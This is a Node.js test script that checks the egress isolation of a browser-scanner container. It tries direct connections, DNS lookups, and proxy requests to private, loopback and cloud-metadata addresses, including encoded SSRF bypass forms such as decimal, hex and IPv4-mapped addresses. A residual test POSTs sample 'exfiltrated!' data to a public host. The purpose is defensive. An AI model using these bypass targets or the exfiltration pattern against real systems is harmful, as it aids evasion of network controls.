// Runs INSIDE the scanner container, as the same user as Chromium. It tries what a compromised
// browser would try and prints one JSON line per attempt: { name, expect, got, ok }.
// "direct" attempts bypass the proxy entirely and must all fail. "proxy" attempts go through the egress
// gateway and are judged by the HTTP status it answers with. Public positive controls must succeed,
// so a blanket block cannot pass.
import net from "node:net";
import dns from "node:dns/promises";
import http from "node:http";
import os from "node:os";
import { readFileSync } from "node:fs";

const results = [];
const note = (name, expect, got) => {
  const ok = expect === got;
  results.push({ name, expect, got, ok });
  console.log(JSON.stringify({ name, expect, got, ok }));
};

const direct = (host, port) =>
  new Promise((resolve) => {
    const s = net.connect({ host, port, timeout: 3000 });
    s.on("connect", () => (s.destroy(), resolve("connected")));
    s.on("timeout", () => (s.destroy(), resolve("failed")));
    s.on("error", () => resolve("failed"));
  });

const PROXY = { host: "egress", port: 3128 };
const viaConnect = (target) =>
  new Promise((resolve) => {
    const req = http.request({ ...PROXY, method: "CONNECT", path: target, timeout: 8000 });
    req.on("connect", (res, socket) => (socket.destroy(), resolve(res.statusCode)));
    req.on("response", (res) => (res.resume(), resolve(res.statusCode)));
    req.on("timeout", () => (req.destroy(), resolve("timeout")));
    req.on("error", () => resolve("error"));
    req.end();
  });
const viaForward = (url, headers = {}) =>
  new Promise((resolve) => {
    const req = http.request({ ...PROXY, method: "GET", path: url, headers, timeout: 8000 });
    req.on("response", (res) => (res.resume(), resolve(res.statusCode)));
    req.on("timeout", () => (req.destroy(), resolve("timeout")));
    req.on("error", () => resolve("error"));
    req.end();
  });

// ---- direct network access: every one of these must fail ----
for (const [name, host, port] of [
  ["direct to a public IP (1.1.1.1:443)", "1.1.1.1", 443],
  ["direct to a public IP (8.8.8.8:80)", "8.8.8.8", 80],
  ["direct to example.com's address", "93.184.215.14", 80],
  ["direct to the cloud metadata address", "169.254.169.254", 80],
  ["direct to a private address (10.0.0.1)", "10.0.0.1", 80],
  ["direct to a private address (192.168.1.1)", "192.168.1.1", 80],
  ["direct to IPv6 public (2606:4700:4700::1111)", "2606:4700:4700::1111", 443],
]) note(name, "failed", await direct(host, port));

// DNS is not a way out either
note("DNS: example.com does not resolve from the scanner", "failed", await dns.lookup("example.com").then(() => "resolved", () => "failed"));
note("DNS: the app's name does not resolve", "failed", await dns.lookup("app").then(() => "resolved", () => "failed"));
note("DNS: host.docker.internal does not resolve", "failed", await dns.lookup("host.docker.internal").then(() => "resolved", () => "failed"));
const gateway = process.argv[2]; // the app container's address on its own network, given by the caller
const victim = process.argv[3]; // a disposable server on the gateway's OUTBOUND network (a stand-in for any private host)
if (gateway) note(`direct to the app container (${gateway}:3000)`, "failed", await direct(gateway, 3000));
if (victim) note(`direct to a private host on the gateway's outbound network (${victim}:80)`, "failed", await direct(victim, 80));
// The scan network's own gateway address (Docker gives an internal network one, but nothing is behind it).
const mine = Object.values(os.networkInterfaces()).flat().find((i) => i.family === "IPv4" && !i.internal)?.address;
if (mine) {
  const dot1 = mine.replace(/\.\d+$/, ".1");
  for (const port of [22, 80, 443, 2375, 3000, 3199, 8080]) note(`direct to the scan network's gateway address (${dot1}:${port})`, "failed", await direct(dot1, port));
}
// Nothing in the scanner container may be reachable over TCP either: no listening TCP socket at all (the browser is driven over a pipe, the control channel is a Unix socket).
const reachableListeners = () =>
  ["/proc/net/tcp", "/proc/net/tcp6"].flatMap((f) => {
    try {
      return readFileSync(f, "utf8").split(String.fromCharCode(10)).slice(1).map((l) => l.trim().split(/\s+/)).filter((c) => c[3] === "0A" && !/^[0-9A-F]{6}7F$|^0{23}1000000$/.test(c[1].split(":")[0]));
    } catch {
      return [];
    }
  });
// (Docker's own DNS stub listens on 127.0.0.11, loopback inside this container only: not reachable from any other.)
const listening = reachableListeners();
note("the scanner container has no TCP listening socket on any non-loopback address", 0, listening.length);
// The only peer on the scanner's network is the gateway; its proxy port is expected, nothing else of it.
note("the egress proxy port is reachable (positive control)", "connected", await direct("egress", 3128));
note("the egress container's other ports are not", "failed", await direct("egress", 22));

// ---- through the gateway ----
note("proxy CONNECT example.com:443 (public, positive control)", 200, await viaConnect("example.com:443"));
note("proxy GET http://example.com/ (public, positive control)", 200, await viaForward("http://example.com/", { host: "example.com" }));
for (const [name, target] of [
  ["CONNECT 127.0.0.1:443", "127.0.0.1:443"],
  ["CONNECT localhost:443", "localhost:443"],
  ["CONNECT [::1]:443", "[::1]:443"],
  ["CONNECT 169.254.169.254:80", "169.254.169.254:80"],
  ["CONNECT 10.0.0.1:443", "10.0.0.1:443"],
  ["CONNECT 172.17.0.1:443", "172.17.0.1:443"],
  ["CONNECT 192.168.1.1:443", "192.168.1.1:443"],
  ["CONNECT the gateway itself (egress:3128)", "egress:3128"],
  ["CONNECT decimal 127.0.0.1 (2130706433:443)", "2130706433:443"],
  ["CONNECT hex 0x7f.1:443", "0x7f.1:443"],
  ["CONNECT short 127.1:443", "127.1:443"],
  ["CONNECT IPv4-mapped [::ffff:7f00:1]:443", "[::ffff:7f00:1]:443"],
  ["CONNECT IPv4-mapped metadata [::ffff:a9fe:a9fe]:80", "[::ffff:a9fe:a9fe]:80"],
  ["CONNECT NAT64 [64:ff9b::7f00:1]:443", "[64:ff9b::7f00:1]:443"],
  ["CONNECT 100.64.0.1:443 (carrier-grade NAT)", "100.64.0.1:443"],
  ["CONNECT public host, port 22", "example.com:22"],
  ["CONNECT public host, port 8080", "example.com:8080"],
  ["CONNECT public host, port 6379", "example.com:6379"],
  ["CONNECT public host, port 25", "example.com:25"],
  ["CONNECT public IP literal, port 22", "1.1.1.1:22"],
]) note(`proxy ${name} is refused`, 403, await viaConnect(target));
for (const [name, url] of [
  ["GET http://127.0.0.1/", "http://127.0.0.1/"],
  ["GET http://169.254.169.254/latest/meta-data/", "http://169.254.169.254/latest/meta-data/"],
  ["GET http://[::1]/", "http://[::1]/"],
  ["GET http://10.0.0.1/", "http://10.0.0.1/"],
  ["GET http://example.com:8080/ (port)", "http://example.com:8080/"],
  ["GET http://example.com:22/ (port)", "http://example.com:22/"],
  ["GET http://user:pass@example.com/ (credentials)", "http://user:pass@example.com/"],
]) note(`proxy ${name} is refused`, 403, await viaForward(url));
if (gateway) {
  note("proxy CONNECT the app container's address :443 is refused (a private address)", 403, await viaConnect(`${gateway}:443`));
  note("proxy GET the app container's address :80 is refused", 403, await viaForward(`http://${gateway}:80/`));
}
if (victim) {
  note("proxy CONNECT a private host on the gateway's outbound network :80 is refused", 403, await viaConnect(`${victim}:80`));
  note("proxy GET a private host on the gateway's outbound network is refused", 403, await viaForward(`http://${victim}:80/`));
}
note("proxy refuses a non-http scheme", 400, await viaForward("ftp://example.com/"));
note("proxy refuses a relative request", 400, await viaForward("/etc/passwd"));

// KNOWN RESIDUAL, shown not hidden: the gateway exists to let the browser reach public sites, so a compromised
// scanner can also send data to ANY public web server on 80/443 through it. Nothing here can stop that.
{
  const status = await new Promise((resolve) => {
    const req = http.request({ ...PROXY, method: "POST", path: "http://example.com/", headers: { host: "example.com", "content-length": 12 }, timeout: 8000 });
    req.on("response", (res) => (res.resume(), resolve(res.statusCode)));
    req.on("timeout", () => (req.destroy(), resolve("timeout")));
    req.on("error", () => resolve("error"));
    req.end("exfiltrated!");
  });
  console.log(JSON.stringify({ residual: true, name: "a compromised scanner can POST data to any public web server on 80/443 through the gateway (data leaves; not preventable by this design)", got: status }));
}

const bad = results.filter((r) => !r.ok).length;
console.log(JSON.stringify({ summary: true, total: results.length, failed: bad }));
process.exit(bad ? 1 : 0);
